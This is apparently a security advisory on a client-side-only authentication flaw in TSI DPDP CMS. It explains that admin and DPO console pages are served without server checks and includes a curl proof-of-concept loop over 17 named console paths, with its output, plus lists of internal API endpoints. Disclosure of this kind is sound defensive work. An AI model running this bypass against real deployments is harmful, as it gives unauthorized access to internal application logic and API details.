# TSI-DPDP-CMS-Client-Side-Only-Authentication-Allows-Complete-Bypass-via-Direct-HTTP-Request

## Class

**Client-Side Enforcement of Server-Side Security** (`CWE-602`)

TSI DPDP CMS implements its entire authentication check in browser-side JavaScript. The server delivers all admin and DPO console pages unconditionally — with HTTP 200 — to any requester. A JavaScript redirect to the login page runs only in a browser after the page has already been fully received. Any HTTP client that does not execute JavaScript (curl, wget, Python requests, Burp Suite, etc.) receives the full page source with no challenge. The server never verifies a credential before serving these files.

**Secondary class:** Missing Authentication for Critical Function (`CWE-306`) — the server-side access control for console HTML pages is entirely absent.

---

## Description

TSI DPDP CMS protects its admin and DPO console pages exclusively through a JavaScript authentication check embedded in each page. When a browser loads a console page, the page's JavaScript reads `localStorage.getItem('authToken')`. If no token is found, JavaScript calls `window.location.href = '../index.html'` to redirect the user to the login screen.

This redirect is a **browser-side UX control, not a security control.** The web server itself performs no authentication before delivering the page. The full HTML, CSS, and JavaScript source — including all internal API endpoint paths, `_func` dispatch values, request parameter schemas, and business logic — is transmitted to the requester before any redirect occurs.

Any HTTP client that does not interpret JavaScript receives the complete page as-is, with no login challenge. The pattern repeats identically across all 17 console pages (5 admin, 12 DPO):

```javascript
// Authentication check — from /console/admin/dashboard.html
const AUTH_TOKEN = localStorage.getItem('authToken');
if (!AUTH_TOKEN) {
    window.location.href = '../index.html';  // Browser redirect only
}
// Full page source and API logic already delivered at this point
```

The server returns `HTTP 200` for every console page regardless of whether the requester has any credentials.

---

## Impact

An unauthenticated attacker who sends a direct HTTP GET request to any console page receives:

- **Complete JavaScript source** of every admin and DPO page — 100KB+ of application logic
- **12+ internal REST endpoint paths** (`/api/v1/admin/ropa`, `/api/v1/admin/breach`, `/api/v1/admin/apikey`, `/api/v1/admin/fiduciary`, etc.)
- **50+ `_func` dispatch values** covering every server-side operation — breach management, ROPA lifecycle, grievance processing, API key generation and revocation, user administration, compliance auditing
- **All required request field names** for every operation — full API contract without guessing
- **Authentication token format and storage schema** — `Authorization: Bearer ${AUTH_TOKEN}` from `localStorage.getItem('authToken')`
- **Role-based routing logic** — complete admin vs. DPO separation logic readable in plaintext
- **Password recovery function names and parameters**

This finding is the **architectural root cause** behind the full API surface exposure documented separately. Because no server-side auth exists on these pages, all downstream information exposure is a direct consequence of this flaw.

---

## Proof of Concept

```bash
# Bypass authentication on all 17 console pages — no credentials, no browser required

for path in \
  /console/admin/dashboard.html \
  /console/admin/fiduciaries.html \
  /console/admin/apps.html \
  /console/admin/users.html \
  /console/admin/apikeys.html \
  /console/dpo/dashboard.html \
  /console/dpo/audit.html \
  /console/dpo/breach.html \
  /console/dpo/compliance.html \
  /console/dpo/grievances.html \
  /console/dpo/legal.html \
  /console/dpo/policies.html \
  /console/dpo/principals.html \
  /console/dpo/reports.html \
  /console/dpo/ropa.html \
  /console/dpo/settings.html \
  /console/dpo/team.html; do
    printf "%-45s %s\n" "$path" \
      "$(curl -s -o /dev/null -w 'HTTP %{http_code}  %{size_download} bytes' \
         http://TARGET_HOST:8080$path)"
done
```

**Output — all 17 pages, zero credentials:**
```
/console/admin/dashboard.html             HTTP 200  21781 bytes
/console/admin/fiduciaries.html           HTTP 200  25697 bytes
/console/admin/apps.html                  HTTP 200  26947 bytes
/console/admin/users.html                 HTTP 200  16209 bytes
/console/admin/apikeys.html               HTTP 200  27467 bytes
/console/dpo/dashboard.html               HTTP 200  15352 bytes
/console/dpo/audit.html                   HTTP 200  18653 bytes
/console/dpo/breach.html                  HTTP 200  31674 bytes
/console/dpo/compliance.html              HTTP 200  33723 bytes
/console/dpo/grievances.html              HTTP 200  30635 bytes
/console/dpo/legal.html                   HTTP 200  23141 bytes
/console/dpo/policies.html                HTTP 200  55326 bytes
/console/dpo/principals.html              HTTP 200  27425 bytes
/console/dpo/reports.html                 HTTP 200  14276 bytes
/console/dpo/ropa.html                    HTTP 200  42080 bytes
/console/dpo/settings.html                HTTP 200  32657 bytes
/console/dpo/team.html                    HTTP 200  17330 bytes
```

**Client-side auth bypass pattern extracted from source:**
```javascript
// This is the ONLY authentication check — it runs in the browser, not the server
const AUTH_TOKEN = localStorage.getItem('authToken');
if (!AUTH_TOKEN) {
    window.location.href = '../index.html';
    // Server has already delivered the full page. Redirect is cosmetic only.
}
```

```bash
# Confirm: no Authorization header → still HTTP 200
curl -s -o /dev/null -w "%{http_code}" http://TARGET_HOST:8080/console/dpo/breach.html
# 200
```
